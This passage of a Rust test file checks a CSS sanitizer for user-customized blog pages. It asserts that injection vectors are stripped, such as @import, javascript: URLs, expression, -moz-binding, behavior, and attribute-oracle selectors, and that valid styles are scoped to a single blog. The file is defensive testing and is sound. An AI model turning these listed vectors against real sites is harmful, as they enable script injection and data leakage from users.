            assert!(!res.css.contains("@import"), "{label} kept @import");
            assert!(!res.css.contains("@font-face"), "{label} kept @font-face");
            assert!(!res.css.contains("platform-protected-island {"), "{label} targeted island");
            assert!(!res.css.contains("platform-shell"), "{label} targeted shell");
            assert!(!res.css.contains("value^="), "{label} kept attr oracle");
            assert!(!res.css.contains("href*="), "{label} kept attr oracle");
            assert!(!res.css.contains("expression"), "{label} kept expression");
            assert!(!res.css.contains("javascript:"), "{label} kept javascript:");
            assert!(!res.css.contains("-moz-binding"), "{label} kept -moz-binding");
            assert!(!res.css.contains("behavior"), "{label} kept behavior");
            assert!(!res.css.contains("position:"), "{label} kept position");
            assert!(!res.css.contains("z-index: 9999"), "{label} kept high z-index");
        }

        let huge_css = ".ycntmod { color: #111; }\n".repeat(600);
        let res_huge = sanitizer.sanitize(&huge_css, laravel::str::Uuid::from_u128(42));
        assert!(res_huge.rule_count <= MAX_CUSTOM_CSS_RULES);
        assert!(!res_huge.warnings.is_empty());

        let too_large = ".ycntmod { color: #123456; }\n".repeat(1500);
        let res_bytes = sanitizer.sanitize(&too_large, laravel::str::Uuid::from_u128(42));
        assert!(!res_bytes.warnings.is_empty());
    }

    #[test]
    fn preserves_valid_yahoo360_hooks_with_ast_prefixing_and_scope() {
        let sanitizer = CssAstSanitizer::new();
        let valid_css = r#"
            BODY.blog_my { background-color: #111827; background-image: url(/storage/y360/bg.webp); }
            BODY.guestbook .ycntmod { opacity: 0.9; }
            #yblogtitle .mbd { color: #fde68a; letter-spacing: 1px; }
            [data-module-type="blast"] { border-radius: 8px; }
            @keyframes floaty { from { opacity: 0.7; } to { opacity: 1; } }
            .ycntmod { animation: floaty 2s ease infinite; z-index: 25; }
            @media (max-width: 768px) { .ycntmod { padding: 8px; } }
        "#;

        let out = sanitizer.sanitize(valid_css, laravel::str::Uuid::from_u128(77));
        assert!(out.warnings.is_empty(), "warnings: {:?}", out.warnings);
        assert!(out.css.contains("@scope (.y360-main) to (.platform-protected-island)"));
        assert!(out.css.contains(r#"#blog-canvas[data-blog-id="00000000-0000-0000-0000-00000000004d"][data-page-context="home"]"#));
        assert!(out.css.contains(r#"#blog-canvas[data-blog-id="00000000-0000-0000-0000-00000000004d"][data-page-context="guestbook"] .ycntmod"#));
        assert!(out.css.contains(r#"#blog-canvas[data-blog-id="00000000-0000-0000-0000-00000000004d"] #yblogtitle .mbd"#));
        assert!(out.css.contains(r#"#blog-canvas[data-blog-id="00000000-0000-0000-0000-00000000004d"] [data-module-type="blast"]"#));
        assert!(out.css.contains("@keyframes y360b00000000-0000-0000-0000-00000000004d_floaty"));
        assert!(out.css.contains("animation: y360b00000000-0000-0000-0000-00000000004d_floaty 2s ease infinite;"));
        assert!(out.css.contains(r#"url("/storage/y360/bg.webp")"#));
        assert!(out.css.contains("@media (max-width: 768px)"));

        // Bare body background rule maps onto outer .y360-shell
        let page_bg = sanitizer.sanitize("body { background-color: #221133; }", laravel::str::Uuid::from_u128(77));
        assert!(page_bg.css.contains(r#".y360-shell:has(#blog-canvas[data-blog-id="00000000-0000-0000-0000-00000000004d"]) { background-color: #221133; }"#));
    }
}
